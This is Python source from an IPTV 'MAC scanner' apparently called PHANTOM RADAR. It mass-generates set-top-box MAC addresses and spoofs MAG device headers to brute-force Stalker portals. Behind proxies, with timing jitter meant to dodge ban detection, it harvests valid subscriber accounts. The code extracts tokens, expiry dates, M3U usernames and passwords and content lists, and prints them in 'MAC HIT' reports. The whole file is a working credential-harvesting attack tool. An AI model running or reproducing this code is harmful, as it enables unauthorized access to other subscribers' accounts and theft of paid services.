MAC_GEN_STOP = _threading.Event()
MAC_GEN_THREAD = [None]
MAC_WORKER_THREADS = []
MAC_SCAN_ACTIVE = _threading.Event()
# ── PATCH v3.3.6 — faster gen rate ──
_MAC_GEN_MAX_PER_SEC = 15000
_MAC_GEN_BATCH = 500
_MAC_DNS_CACHE = {}


def _mac_norm(mac):
    if not mac:
        return ''
    s = str(mac).strip().upper()
    hex_only = re.sub(r'[^0-9A-F]', '', s)
    if len(hex_only) != 12:
        return ''
    return ':'.join(hex_only[i:i + 2] for i in range(0, 12, 2))


def _mac_valid(mac):
    m = _mac_norm(mac)
    return bool(m and re.match(r'^([0-9A-F]{2}:){5}[0-9A-F]{2}$', m))


def _mac_random():
    """Fast, unlimited-safe MAC generator. Never stalls."""
    with MAC_OUI_LOCK:
        prefixes = [p for p, _ in MAC_TYPE_CATALOG if p in MAC_OUI_SELECTED]
    if not prefixes:
        prefixes = [p for p, _ in MAC_TYPE_CATALOG]
    if not prefixes:
        return "00:1A:79:00:00:00"
    prefix = _random.choice(prefixes).upper()
    b1 = _random.randint(0, 255)
    b2 = _random.randint(0, 255)
    b3 = _random.randint(0, 255)
    m = f"{prefix}:{b1:02X}:{b2:02X}:{b3:02X}"
    with _MAC_SEEN_LOCK:
        if m not in _MAC_SEEN:
            _MAC_SEEN.add(m)
            _MAC_GEN_COUNTER[0] += 1
            if len(_MAC_SEEN) > _MAC_SEEN_SOFT_CAP:
                try:
                    _MAC_SEEN.clear()
                except Exception:
                    pass
            return m
    prefix = _random.choice(prefixes).upper()
    b1 = _random.randint(0, 255)
    b2 = _random.randint(0, 255)
    b3 = _random.randint(0, 255)
    m = f"{prefix}:{b1:02X}:{b2:02X}:{b3:02X}"
    with _MAC_SEEN_LOCK:
        _MAC_SEEN.add(m)
        _MAC_GEN_COUNTER[0] += 1
    return m


_MAC_CASCADE = {'prefix_idx': 0, 'counter': 0}
_MAC_CASCADE_LOCK = _threading.Lock()


def _mac_next_cascade():
    try:
        with MAC_OUI_LOCK:
            prefixes = [
                p for p,
                _ in MAC_TYPE_CATALOG if p in MAC_OUI_SELECTED]
        if not prefixes:
            prefixes = [p for p, _ in MAC_TYPE_CATALOG]
        if not prefixes:
            return None
        with _MAC_CASCADE_LOCK:
            prefix = prefixes[_MAC_CASCADE['prefix_idx'] % len(prefixes)]
            c = _MAC_CASCADE['counter']
            m = f"{prefix}:{(c >> 16) & 0xFF:02X}:{(c >> 8) & 0xFF:02X}:{c & 0xFF:02X}"
            _MAC_CASCADE['counter'] += 1
            if _MAC_CASCADE['counter'] > 0xFFFFFF:
                _MAC_CASCADE['counter'] = 0
                _MAC_CASCADE['prefix_idx'] = (
                    _MAC_CASCADE['prefix_idx'] + 1) % max(1, len(prefixes))
        with _MAC_SEEN_LOCK:
            _MAC_SEEN.add(m)
            _MAC_GEN_COUNTER[0] += 1
            if len(_MAC_SEEN) > _MAC_SEEN_SOFT_CAP:
                try:
                    _MAC_SEEN.clear()
                except Exception:
                    pass
        return m
    except Exception:
        return _mac_random()


def _mac_next():
    try:
        if STATE.get('mac_gen_mode', 'random') == 'cascade':
            for _ in range(20):
                m = _mac_next_cascade()
                if m:
                    return m
            return _mac_random()
        return _mac_random()
    except Exception:
        return _mac_random()


def _mac_from_combo_line(line):
    if not line:
        return None, None
    raw = line.strip()
    if not raw or raw.startswith('#'):
        return None, None
    parts = re.split(r'[|,\s]+', raw, 1)
    mac_part = parts[0].strip()
    portal_part = parts[1].strip() if len(parts) > 1 else ''
    m = _mac_norm(mac_part)
    if not _mac_valid(m):
        return None, None
    portal = portal_part
    if portal:
        portal = portal.replace(
            'http://',
            '').replace(
            'https://',
            '').split('/')[0].strip()
    return m, portal or None


def _mac_gen_loop():
    interval = 1.0 / max(1.0, _MAC_GEN_MAX_PER_SEC / float(_MAC_GEN_BATCH))
    last_target_check = 0.0
    while not MAC_GEN_STOP.is_set() and not EXIT_FLAG.is_set():
        try:
            if not STATE.get('mac_autogen', True):
                _time.sleep(0.35)
                continue
            try:
                _target = int(STATE.get('mac_gen_target', 0) or 0)
            except Exception:
                _target = 0
            if _target > 0 and _MAC_GEN_COUNTER[0] >= _target:
                _time.sleep(0.5)
                continue
            qsize = MAC_QUEUE.qsize()
            if qsize >= MAC_QUEUE_SOFT_CAP:
                _time.sleep(0.05)
                continue
            if qsize > MAC_QUEUE_SOFT_CAP * 0.9:
                _time.sleep(0.02)
                continue
            t_start = _time.time()
            pushed = 0
            for _ in range(_MAC_GEN_BATCH):
                if MAC_GEN_STOP.is_set() or EXIT_FLAG.is_set():
                    break
                if MAC_QUEUE.qsize() >= MAC_QUEUE_SOFT_CAP:
                    break
                if _target > 0 and _MAC_GEN_COUNTER[0] >= _target:
                    break
                try:
                    MAC_QUEUE.put_nowait(_mac_next())
                    pushed += 1
                except _queue.Full:
                    break
                except Exception:
                    break
            if pushed:
                with STATE_LOCK:
                    STATE['mac_total_live'] = STATE.get(
                        'mac_total_live', 0) + pushed
                    STATE['total'] = STATE.get('total', 0) + pushed
            now = _time.time()
            if now - last_target_check > 1.0:
                last_target_check = now
                if _target > 0 and _MAC_GEN_COUNTER[0] >= _target:
                    try:
                        RADAR_BEEP.boost(2.0)
                    except Exception:
                        pass
            elapsed = _time.time() - t_start
            sleep_for = interval - elapsed
            if sleep_for > 0:
                _time.sleep(sleep_for)
            else:
                _time.sleep(0.001)
        except Exception:
            _time.sleep(0.15)


def _start_mac_generator():
    MAC_GEN_STOP.clear()
    try:
        if MAC_GEN_THREAD[0] is None or not MAC_GEN_THREAD[0].is_alive():
            MAC_GEN_THREAD[0] = _threading.Thread(
                target=_mac_gen_loop, daemon=True, name="mac-gen")
            MAC_GEN_THREAD[0].start()
    except Exception:
        pass


def _stop_mac_generator():
    try:
        MAC_GEN_STOP.set()
    except Exception:
        pass


def _mac_force_seed(count=10000):
    injected = 0
    for _ in range(count):
        try:
            MAC_QUEUE.put_nowait(_mac_next())
            injected += 1
        except _queue.Full:
            break
        except Exception:
            break
    return injected


def _mac_seed_from_files(paths):
    total = 0
    for p in paths:
        if not p or not _C.path.isfile(p):
            continue
        try:
            with open(p, 'r', encoding='utf-8', errors='ignore') as f:
                for line in f:
                    m, _portal = _mac_from_combo_line(line)
                    if not m:
                        continue
                    with _MAC_SEEN_LOCK:
                        if m in _MAC_SEEN:
                            continue
                        _MAC_SEEN.add(m)
                    try:
                        MAC_QUEUE.put_nowait(m)
                        total += 1
                    except _queue.Full:
                        return total
        except Exception:
            continue
    return total


_MAC_REALBLUE_UA = ("Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 "
                    "(KHTML, like Gecko) MAG200 stbapp ver: 4 rev: 3020 Mobile Safari/533.3")


def _mag_headers_for_mac(mac, token=None, extra=None,
                         variant='default', portal=None):
    portal = portal or STATE.get('mac_portal', '')
    base_ua = _random.choice(MAC_MAG_UAS)
    if variant == 'old':
        base_ua = "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG200 stbapp ver: 2 rev: 250 Safari/533.3"
    elif variant == 'mag':
        base_ua = "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG254 stbapp ver: 3 rev: 350 Safari/533.3"
    elif variant == 'realblue':
        base_ua = _MAC_REALBLUE_UA
    h = {
        'User-Agent': base_ua,
        'Referer': f"http://{portal}/c/",
        'Accept': 'application/json,application/javascript,text/javascript,text/html,*/*',
        'Cookie': f"mac={mac}; stb_lang=en; timezone=Europe/Paris;",
        'Accept-Encoding': 'gzip, deflate', 'Connection': 'Keep-Alive',
        'X-User-Agent': 'Model: MAG254; Link: Ethernet'}
    if token:
        h['Authorization'] = f"Bearer {token}"
    if extra:
        h.update(extra)
    return h


def _apply_request_delay():
    try:
        dms = int(STATE.get('delay_ms', 0))
    except Exception:
        dms = 0
    if dms <= 0:
        return
    # JITTER: ±25% so every request interval is different (defeats regex ban
    # detection)
    jitter = _random.uniform(0.75, 1.25)
    actual = (dms / 1000.0) * jitter
    end = _time.time() + actual
    while _time.time() < end:
        if STOP_FLAG.is_set() or EXIT_FLAG.is_set():
            return
        _time.sleep(min(0.10, max(0.0, end - _time.time())))


def _mac_do_get(url, mac, token=None, timeout=6, proxy=None,
                stream=False, variant='default'):
    _apply_request_delay()
    hdrs = _mag_headers_for_mac(mac, token, variant=variant)
    proxies = proxy or None
    if _CS_SESSION is not None and STATE.get('cs_enabled'):
        try:
            r = _CS_SESSION.get(url, timeout=timeout, verify=False, headers=hdrs,
                                proxies=proxies, stream=stream, allow_redirects=False)
            if r is not None and r.status_code < 500:
                return r
            try:
                if r is not None:
                    r.close()
            except Exception:
                pass
        except Exception:
            pass
    try:
        return _requests.get(url, timeout=timeout, verify=False, headers=hdrs,
                             proxies=proxies, stream=stream, allow_redirects=False)
    except Exception:
        return None


# ═══ MAC TOKEN CACHE — reuse handshake token across multi-path attempts ═══
_MAC_TOKEN_CACHE = {}
_MAC_TOKEN_CACHE_LOCK = _threading.Lock()
_MAC_TOKEN_CACHE_TTL = 300
_MAC_TOKEN_CACHE_MAX = 5000


def _mac_token_get(portal, mac):
    try:
        key = (portal, mac)
        with _MAC_TOKEN_CACHE_LOCK:
            entry = _MAC_TOKEN_CACHE.get(key)
            if entry and entry[1] > _time.time():
                return entry[0]
            if entry:
                _MAC_TOKEN_CACHE.pop(key, None)
        return None
    except Exception:
        return None


def _mac_token_set(portal, mac, token):
    try:
        if not token or len(token) < 8:
            return
        key = (portal, mac)
        with _MAC_TOKEN_CACHE_LOCK:
            _MAC_TOKEN_CACHE[key] = (token, _time.time() + _MAC_TOKEN_CACHE_TTL)
            if len(_MAC_TOKEN_CACHE) > _MAC_TOKEN_CACHE_MAX:
                now = _time.time()
                for k in [k for k, v in _MAC_TOKEN_CACHE.items() if v[1] <= now]:
                    _MAC_TOKEN_CACHE.pop(k, None)
                if len(_MAC_TOKEN_CACHE) > _MAC_TOKEN_CACHE_MAX:
                    items = sorted(_MAC_TOKEN_CACHE.items(), key=lambda kv: kv[1][1])
                    for k, _ in items[:len(items) // 2]:
                        _MAC_TOKEN_CACHE.pop(k, None)
    except Exception:
        pass


def _mac_token_invalidate(portal, mac):
    try:
        with _MAC_TOKEN_CACHE_LOCK:
            _MAC_TOKEN_CACHE.pop((portal, mac), None)
    except Exception:
        pass


def _mac_handshake(portal, path, mac, proxy=None, timeout=3,
                   scheme='http', variant='default'):
    url = f"{scheme}://{portal}/{path}?type=stb&action=handshake&prehash=false&JsHttpRequest=1-xml"
    r = _mac_do_get(url, mac, timeout=timeout, proxy=proxy, variant=variant)
    if r is None or r.status_code != 200:
        return None
    try:
        txt = r.text or ''
    except Exception:
        txt = ''
    if 'token' not in txt:
        return None
    try:
        token = txt.replace('{"js":{"token":"', '').split('"')[0]
        if not token or len(token) < 8:
            return None
        return token
    except Exception:
        return None


def _mac_profile(portal, path, mac, token, proxy=None,
                 timeout=3, scheme='http', variant='default'):
    url = f"{scheme}://{portal}/{path}?type=stb&action=get_profile&JsHttpRequest=1-xml"
    r = _mac_do_get(
        url,
        mac,
        token,
        timeout=timeout,
        proxy=proxy,
        variant=variant)
    if r is None or r.status_code != 200:
        return None
    try:
        txt = r.text or ''
    except Exception:
        return None
    if '"id":' not in txt:
        return None
    return txt


def _mac_account_info(portal, path, mac, token, proxy=None,
                      timeout=3, scheme='http', variant='default'):
    url = f"{scheme}://{portal}/{path}?type=account_info&action=get_main_info&JsHttpRequest=1-xml"
    r = _mac_do_get(
        url,
        mac,
        token,
        timeout=timeout,
        proxy=proxy,
        variant=variant)
    if r is None or r.status_code != 200:
        return None
    try:
        txt = r.text or ''
    except Exception:
        return None
    if 'phone' not in txt and 'end_date' not in txt and 'mac' not in txt:
        return None
    return txt


def _mac_extract_expiry(info_txt):
    if not info_txt:
        return 'LIFETIME'
    try:
        if 'end_date' in info_txt:
            return info_txt.split('end_date":"')[1].split('"')[0] or 'LIFETIME'
    except Exception:
        pass
    try:
        if 'phone":"' in info_txt:
            return info_txt.split('phone":"')[1].split('"')[0] or 'LIFETIME'
    except Exception:
        pass
    return 'LIFETIME'


def _mac_extract_name(info_txt):
    if not info_txt:
        return '-'
    try:
        if 'name":"' in info_txt:
            return info_txt.split('name":"')[1].split('"')[0] or '-'
    except Exception:
        pass
    return '-'


def _mac_first_channel(portal, path, mac, token, proxy=None, scheme='http'):
    url = f"{scheme}://{portal}/{path}?type=itv&action=get_all_channels&force_ch_link_check=&JsHttpRequest=1-xml"
    r = _mac_do_get(url, mac, token, timeout=6, proxy=proxy)
    if r is None or r.status_code != 200:
        return None
    try:
        txt = r.text or ''
        if '"ch_id"' in txt:
            return txt.split('ch_id":"')[1].split('"')[0]
    except Exception:
        pass
    return None


def _mac_m3u_link(portal, path, mac, token, proxy=None, scheme='http'):
    cid = _mac_first_channel(portal, path, mac, token, proxy, scheme=scheme)
    if not cid:
        return None, None, None, None
    url = f"{scheme}://{portal}/{path}?type=itv&action=create_link&cmd=ffmpeg%20http://localhost/ch/{cid}_&series=&forced_storage=0&disable_ad=0&download=0&force_ch_link_check=0&JsHttpRequest=1-xml"
    r = _mac_do_get(url, mac, token, timeout=8, proxy=proxy)
    if r is None or r.status_code != 200:
        return None, None, None, None
    try:
        txt = r.text or ''
        if 'ffmpeg ' not in txt:
            return None, None, None, None
        link = txt.split('ffmpeg ')[1].split('"')[0].replace('\\/', '/')
        host = link.split('://')[1].split('/')[0] if '://' in link else portal
        pieces = link.replace('live/', '').split('/')
        user = pieces[3] if len(pieces) > 4 else ''
        pwd = pieces[4] if len(pieces) > 5 else ''
        m3u = f"{scheme}://{host}/get.php?username={user}&password={pwd}&type=m3u_plus"
        return m3u, host, user, pwd
    except Exception:
        return None, None, None, None


def _validate_mac_m3u(m3u_link, proxy=None):
    """STRICT: only accept M3U if get.php returns real #EXTINF."""
    if not m3u_link:
        return False
    try:
        r = _do_get(m3u_link, timeout=6, stream=True, proxy=proxy)
        if r is None or r.status_code != 200:
            return False
        buf = b""
        try:
            for c in r.iter_content(chunk_size=16384):
                buf += c
                if b"#EXTINF" in buf:
                    try:
                        r.close()
                    except Exception:
                        pass
                    return True
                if len(buf) >= 262144:
                    break
        except Exception:
            pass
        try:
            r.close()
        except Exception:
            pass
    except Exception:
        pass
    return False


def check_mac(portal, path, mac, proxy=None, scheme='http', variant='default'):

    try:
        if variant == 'https':
            schemes_to_try = ['https', 'http']
        elif scheme == 'auto':
            schemes_to_try = ['http', 'https']
        else:
            schemes_to_try = [scheme]
        last_state = 'invalid'
        for sch in schemes_to_try:
            if STOP_FLAG.is_set():
                return ('error', None)
            try:
                # TOKEN CACHE: try cached token first
                token = _mac_token_get(portal, mac)
                _token_is_cached = bool(token)
                if not token:
                    token = _mac_handshake(
                        portal, path, mac, proxy, scheme=sch, variant=variant)
                if not token:
                    with STATE_LOCK:
                        STATE['status_code'] = 'NO-TOKEN'
                    last_state = 'invalid'
                    continue
                prof = _mac_profile(
                    portal,
                    path,
                    mac,
                    token,
                    proxy,
                    scheme=sch,
                    variant=variant)
                if not prof and _token_is_cached:
                    # Cached token no longer valid — invalidate, do fresh handshake
                    _mac_token_invalidate(portal, mac)
                    _token_is_cached = False
                    token = _mac_handshake(
                        portal, path, mac, proxy, scheme=sch, variant=variant)
                    if token:
                        prof = _mac_profile(
                            portal, path, mac, token, proxy,
                            scheme=sch, variant=variant)
                if not prof:
                    with STATE_LOCK:
                        STATE['status_code'] = 'NO-PROFILE'
                    last_state = 'invalid'
                    continue
                info = _mac_account_info(
                    portal, path, mac, token, proxy, scheme=sch, variant=variant)
                if not info:
                    with STATE_LOCK:
                        STATE['status_code'] = 'NO-INFO'
                    last_state = 'invalid'
                    continue
                # Success — cache the valid token for reuse on retry
                _mac_token_set(portal, mac, token)
                with STATE_LOCK:
                    STATE['status_code'] = '200'
                return ('valid', {'token': token, 'profile': prof, 'info': info,
                                  'path': path, 'scheme': sch})
            except _requests.exceptions.Timeout:
                with STATE_LOCK:
                    STATE['status_code'] = 'TIMEOUT'
                    STATE['errors'] += 1
                last_state = 'error'
            except _requests.exceptions.ConnectionError:
                with STATE_LOCK:
                    STATE['status_code'] = 'CONN'
                    STATE['errors'] += 1
                last_state = 'error'
            except Exception:
                with STATE_LOCK:
                    STATE['status_code'] = 'ERR'
                    STATE['errors'] += 1
                last_state = 'error'
        return (last_state, None)
    except Exception:
        try:
            with STATE_LOCK:
                STATE['errors'] += 1
        except Exception:
            pass
        return ('error', None)


def _mac_auto_portal_scan(portal, mac, proxy=None):
    with MAC_PATH_LOCK:
        selected = sorted(MAC_PATH_SELECTED)
    for idx in selected:
        if idx >= len(MAC_PATH_CATALOG):
            continue
        path, _label, variant = MAC_PATH_CATALOG[idx]
        scheme = 'https' if variant == 'https' else 'http'
        if STOP_FLAG.is_set():
            return (None, 'error', None)
        try:
            state, info = check_mac(
                portal, path, mac, proxy, scheme=scheme, variant=variant)
        except Exception:
            continue
        if state == 'valid':
            return (path, 'valid', info)
    return (None, 'invalid', None)

# ═══ MAC STALKER FULL METADATA FETCH ═══


def fetch_mac_portal_data(portal, path, mac, token, proxy=None, scheme='http',
                          max_channels=5000, max_vod=2000, max_series=2000):
    result = {
        'live_channels': [], 'live_cats': {},
        'vod_items': [], 'vod_cats': {},
        'series_items': [], 'series_cats': {},
        'live_count': 0, 'vod_count': 0, 'series_count': 0,
        'channel_names': [], 'vod_names': [], 'series_names': [],
        'playable': 0, 'error': None,
    }

    def _api(action, type_='itv', extra=''):
        try:
            url = f"{scheme}://{portal}/{path}?type={type_}&action={action}{extra}&JsHttpRequest=1-xml"
            r = _mac_do_get(url, mac, token, timeout=12, proxy=proxy)
            if r is None or r.status_code != 200:
                return None
            try:
                return r.json()
            except Exception:
                return None
        except Exception:
            return None

    def _walk_categories(action, type_):
        cats = {}
        j = _api(action, type_)
        if not j:
            return cats
        js = j.get('js')
        items = None
        if isinstance(js, list):
            items = js
        elif isinstance(js, dict):
            items = js.get('data') or js.get('results') or []
        if not isinstance(items, list):
            return cats
        for g in items:
            if not isinstance(g, dict):
                continue
            gid = str(g.get('id') or g.get('category_id') or '')
            gtitle = g.get('title') or g.get(
                'category_name') or g.get('name') or ''
            if gid:
                cats[gid] = gtitle
        return cats
    try:
        result['live_cats'] = _walk_categories('get_genres', 'itv')
    except Exception:
        pass
    try:
        result['vod_cats'] = _walk_categories('get_categories', 'vod')
    except Exception:
        pass
    try:
        result['series_cats'] = _walk_categories('get_categories', 'series')
    except Exception:
        pass
    chans = []
    for action in ('get_all_channels', 'get_ordered_list'):
        extra = '&category=*' if action == 'get_ordered_list' else '&force_ch_link_check='
        j = _api(action, 'itv', extra)
        if not j:
            continue
        js = j.get('js')
        if isinstance(js, dict):
            chans = js.get('data') or js.get('results') or []
        elif isinstance(js, list):
            chans = js
        if chans:
            break
    if isinstance(chans, list):
        result['live_channels'] = chans[:max_channels]
        result['live_count'] = len(chans)
        for ch in chans[:max_channels]:
            if not isinstance(ch, dict):
                continue
            nm = ch.get('name') or ch.get('title') or ''
            if nm:
                result['channel_names'].append(str(nm))
    vods = []
    for action in ('get_all_vod', 'get_ordered_list'):
        extra = '&category=*' if action == 'get_ordered_list' else ''
        j = _api(action, 'vod', extra)
        if not j:
            continue
        js = j.get('js')
        if isinstance(js, dict):
            vods = js.get('data') or js.get('results') or []
        elif isinstance(js, list):
            vods = js
        if vods:
            break
    if isinstance(vods, list):
        result['vod_items'] = vods[:max_vod]
        result['vod_count'] = len(vods)
        for v in vods[:max_vod]:
            if not isinstance(v, dict):
                continue
            nm = v.get('name') or v.get('o_name') or v.get('title') or ''
            if nm:
                result['vod_names'].append(str(nm))
    ser = []
    for action in ('get_ordered_list', 'get_all_series'):
        extra = '&category=*' if action == 'get_ordered_list' else ''
        j = _api(action, 'series', extra)
        if not j:
            continue
        js = j.get('js')
        if isinstance(js, dict):
            ser = js.get('data') or js.get('results') or []
        elif isinstance(js, list):
            ser = js
        if ser:
            break
    if isinstance(ser, list):
        result['series_items'] = ser[:max_series]
        result['series_count'] = len(ser)
        for s in ser[:max_series]:
            if not isinstance(s, dict):
                continue
            nm = s.get('name') or s.get('title') or ''
            if nm:
                result['series_names'].append(str(nm))
    return result


def build_mac_hit_text(portal, path, mac, info, proxy_label, dns=None, m3u_link=None,
                       real_host=None, m3u_user=None, m3u_pwd=None, portal_data=None):
    if STATE.get('compact_hits', False):
        return _build_compact_mac_hit(portal, path, mac, info, proxy_label, dns,
                                      m3u_link, real_host, m3u_user, m3u_pwd, portal_data)
    BAR = '  # ═' * 64
    now = _dt.datetime.now().strftime('%d.%m.%Y %H:%M:%S')
    expiry, _ = parse_expiry_robust(info.get('info'))
    name = _mac_extract_name(info.get('profile'))
    _scheme = info.get('scheme', 'http') if isinstance(info, dict) else 'http'
    out = [BAR,
           '   📡 PHANTOM RADAR  —  MAC HIT  —  STALKER PORTAL (Bay: Entertainmet)',
           f'        SCANNER: {SCANNER_USER}', f'        {AUTHOR_LINE}',
           f'            {MOTTO}', f'        𝐌𝐎𝐈𝐒𝐄𝐒 𝐈𝐒𝐀𝐈𝐀𝐇 MAC RECON  {VERSION_DISPLAY}', BAR,
           f'  [CAPTURED]     {now}', f'  [TYPE]         MAC / STALKER PORTAL',
           f'  [PROXY]        {proxy_label}',
           f'  [VPN]          {"ENABLED · " + str(STATE.get("vpn_country", "??")) if STATE.get("vpn_enabled") else "DISABLED"}',
              
           f'  [CLOUDSCRAPER] {"ENABLED ✓" if STATE.get("cs_enabled") else "DISABLED"}', '',
               
           '  ─── TARGET ───', f'  PORTAL DNS:    {portal}', f'  PORTAL PATH:   {path}',
           f'  PORTAL SCHEME: {_scheme}',
           f'  PORTAL URL:    {_scheme}://{portal}/c/', f'  MAC:           {mac}',
           f'  DEVICE NAME:   {name}', f'  EXPIRY:        {expiry}',
           f'  TOKEN:         {str(info.get("token", "-"))[:48]}...']
    if m3u_link:
        out += ['', '  ─── XTREAM / M3U EXTRACTED ───', f'  M3U URL:       {m3u_link}',
                f'  REAL HOST:     {_scheme}://{real_host}/c/', f'  USERNAME:      {m3u_user}',
                f'  PASSWORD:      {m3u_pwd}',
                f'  PLAYER API:    {_scheme}://{real_host}/player_api.php?username={m3u_user}&password={m3u_pwd}']
    pd = portal_data or {}
    if pd:
        lc = pd.get('live_count', 0)
        vc = pd.get('vod_count', 0)
        sc = pd.get('series_count', 0)
        out += ['', '  ─── CONTENT SUMMARY (STALKER PORTAL) ───',
                f'  LIVE TV CHANNELS:    {lc}',
                f'  VOD / MOVIES:        {vc}',
                f'  TV SHOWS / SERIES:   {sc}',
                f'  LIVE GROUP COUNT:    {len(pd.get("live_cats", {}))}',
                f'  VOD CATEGORY COUNT:  {len(pd.get("vod_cats", {}))}',
                f'  SERIES CAT COUNT:    {len(pd.get("series_cats", {}))}']
        live_cats = pd.get('live_cats', {}) or {}
        if live_cats:
            out += ['', '  ─── LIVE TV GROUPS (genres) ───']
            gc = {}
            for ch in pd.get('live_channels', []):
                if not isinstance(ch, dict):
                    continue
                gid = str(ch.get('tv_genre_id') or ch.get('genre_id') or '')
                if gid:
                    gc[gid] = gc.get(gid, 0) + 1
            for gid, gname in sorted(live_cats.items(),
                                     key=lambda kv: str(kv[1]).lower()):
                try:
                    flag, _lbl = detect_country_flag(gname)
                    fl = f"{flag} " if flag else ""
                except Exception:
                    fl = ""
                cnt = gc.get(gid, 0)
                out.append(f'    {fl}[{gid}]  {gname}  ({cnt} channels)')
        chans = pd.get('channel_names', [])
        if chans:
            out += ['',
                    f'  ─── LIVE CHANNEL LIST ({len(chans)} shown, first 150) ───']
            try:
                chans = [apply_extra_flag_replacements(c) for c in chans]
            except Exception:
                pass
            for i in range(0, min(len(chans), 150), 3):
                out.append(f'    ' + ' | '.join(chans[i:i + 3]))
            if len(chans) > 150:
                out.append(f'    ... (+ {len(chans) - 150} more channels)')
        vod_cats = pd.get('vod_cats', {}) or {}
        if vod_cats:
            out += ['', '  ─── VOD / MOVIE GROUPS ───']
            vgc = {}
            for v in pd.get('vod_items', []):
                if not isinstance(v, dict):
                    continue
                cid = str(v.get('category_id') or v.get('tv_genre_id') or '')
                if cid:
                    vgc[cid] = vgc.get(cid, 0) + 1
            for cid, cname in sorted(vod_cats.items(),
                                     key=lambda kv: str(kv[1]).lower()):
                try:
                    flag, _ = detect_country_flag(cname)
                    fl = f"{flag} " if flag else ""
                except Exception:
                    fl = ""
                cnt = vgc.get(cid, 0)
                out.append(f'    {fl}[{cid}]  {cname}  ({cnt} items)')
        vnames = pd.get('vod_names', [])
        if vnames:
            out += ['', f'  ─── VOD LIST ({len(vnames)} shown, first 100) ───']
            try:
                vnames = [apply_extra_flag_replacements(x) for x in vnames]
            except Exception:
                pass
            for i in range(0, min(len(vnames), 100), 2):
                out.append(f'    ' + ' | '.join(vnames[i:i + 2]))
            if len(vnames) > 100:
                out.append(f'    ... (+ {len(vnames) - 100} more VOD items)')
        ser_cats = pd.get('series_cats', {}) or {}
        if ser_cats:
            out += ['', '  ─── SERIES GROUPS ───']
            sgc = {}
            for s in pd.get('series_items', []):
                if not isinstance(s, dict):
                    continue
                cid = str(s.get('category_id') or s.get('tv_genre_id') or '')
                if cid:
                    sgc[cid] = sgc.get(cid, 0) + 1
            for cid, cname in sorted(ser_cats.items(),
                                     key=lambda kv: str(kv[1]).lower()):
                try:
                    flag, _ = detect_country_flag(cname)
                    fl = f"{flag} " if flag else ""
                except Exception:
                    fl = ""
                cnt = sgc.get(cid, 0)
                out.append(f'    {fl}[{cid}]  {cname}  ({cnt} series)')
        s_names = pd.get('series_names', [])
        if s_names:
            out += ['',
                    f'  ─── SERIES LIST ({len(s_names)} shown, first 100) ───']
            try:
                s_names = [apply_extra_flag_replacements(x) for x in s_names]
            except Exception:
                pass
            for i in range(0, min(len(s_names), 100), 2):
                out.append(f'    ' + ' | '.join(s_names[i:i + 2]))
            if len(s_names) > 100:
                out.append(f'    ... (+ {len(s_names) - 100} more series)')
    if dns:
        out += [
            '',
              '  ─── SERVER INTEL ───', 
            f'  IP:            {dns.get("ip", "-")}',
            f'  COUNTRY:       {dns.get("country", "-")} ({dns.get("country_code", "")})',
            f'  CITY:          {dns.get("city", "-")}',
            f'  ISP:           {dns.get("isp", "-")}',
            f'  CLOUDFLARE:    {"YES" if dns.get("cloudflare") else "NO"}'
            ]
    out += ['', BAR, f'  END OF MAC REPORT — {AUTHOR_LINE}', BAR, '']
    return '\n'.join(out)

# ═══════════════════════════════════════════════════════════════════
#  COMPACT HITS (only counts + country flags)
# ═══════════════════════════════════════════════════════════════════


def _compact_country_counts(cats):
    counts = {}
    for c in (cats.get('live_cats', []) +
              cats.get('vod_cats', []) + cats.get('series_cats', [])):
        f, lbl = detect_country_flag(c)
        if not lbl:
            continue
        prev = counts.get(lbl, ('', 0))
        counts[lbl] = (f or prev[0], prev[1] + 1)
    return counts


def _compact_country_summary_lines(cats):
    counts = _compact_country_counts(cats)
    if not counts:
        return ['    (no recognised country groups)']
    lines = []
    for lbl, (f, c) in sorted(counts.items(),
                              key=lambda kv: (kv[0] == 'Other', kv[0])):
        lines.append(f'    {f or "  "} {lbl:<18}  x{c}')
    return lines


def _build_compact_m3u_hit(portal, user, pwd, exp, info, cats, cs_enabled, proxy_label,
                           dns=None, user_status='UNKNOWN', vpn_label='UNKNOWN',
                           vpn_reason='', left_days='-', image_status='-',
                           image_detail='-', has_xtream=True, has_m3u=True):
    BAR = '  # ═' * 44
    ls = cats.get('live_streams', 0)
    vs = cats.get('vod_streams', 0)
    ss = cats.get('series_total', 0)
    lc = cats.get('live_cats', [])
    vc = cats.get('vod_cats', [])
    sc_ = cats.get('series_cats', [])
    out = [BAR,
           '   📡 PHANTOM RADAR  —  COMPACT M3U HIT (Bay: Entertainmet)',
           f'        SCANNER: {SCANNER_USER}',
           f'        {AUTHOR_LINE}',
           f'        {MOTTO}',
           f'        𝐌𝐎𝐈𝐒𝐄𝐒 𝐈𝐒𝐀𝐈𝐀𝐇 RECON  {VERSION_DISPLAY}', BAR,
           f'  [CAPTURED]     {_dt.datetime.now().strftime("%d.%m.%Y %H:%M:%S")}',
           f'  [TYPE]         M3U / XTREAM (COMPACT)',
           f'  [PROXY]        {proxy_label}',
           f'  [VPN]          {"ENABLED · " + str(STATE.get("vpn_country", "??")) if STATE.get("vpn_enabled") else "DISABLED"}',
           f'  [CLOUDSCRAPER] {"ENABLED ✓" if cs_enabled else "DISABLED"}',
           f'  [USER STATUS]  {user_status}',
           '',
           f'  PORTAL:    {portal}',
           f'  USERNAME:  {user}',
           f'  PASSWORD:  {pwd}',
           f'  EXPIRY:    {_ts(exp, "%d.%m.%Y", "UNLIMITED")}',
           f'  LEFT DAYS: {left_days}',
           f'  IMAGE:     {image_status}',
           f'  XTREAM:    {"YES" if has_xtream else "NO"}   M3U: {"YES" if has_m3u else "NO"}']
    if info.get('active_cons') is not None and info.get(
            'max_connections') is not None:
        out.append(
            f'  CONNS:     {info.get("active_cons")}/{info.get("max_connections")}')
    out += ['',
            '  ─── CONTENT COUNTS (compact) ───',
            f'  LIVE CHANNELS:  {ls}',
            f'  VOD / MOVIES:   {vs}',
            f'  SERIES:         {ss}',
            f'  LIVE GROUPS:    {len(lc)}',
            f'  VOD GROUPS:     {len(vc)}',
            f'  SERIES GROUPS:  {len(sc_)}',
            '',
            '  ─── COUNTRY GROUPS (flag · count) ───']
    out += _compact_country_summary_lines(cats)
    if dns:
        out += ['',
                f'  DNS: {dns.get("ip", "-")}  {dns.get("country", "-")}  '
                f'{dns.get("city", "-")}  CF:{"Y" if dns.get("cloudflare") else "N"}']
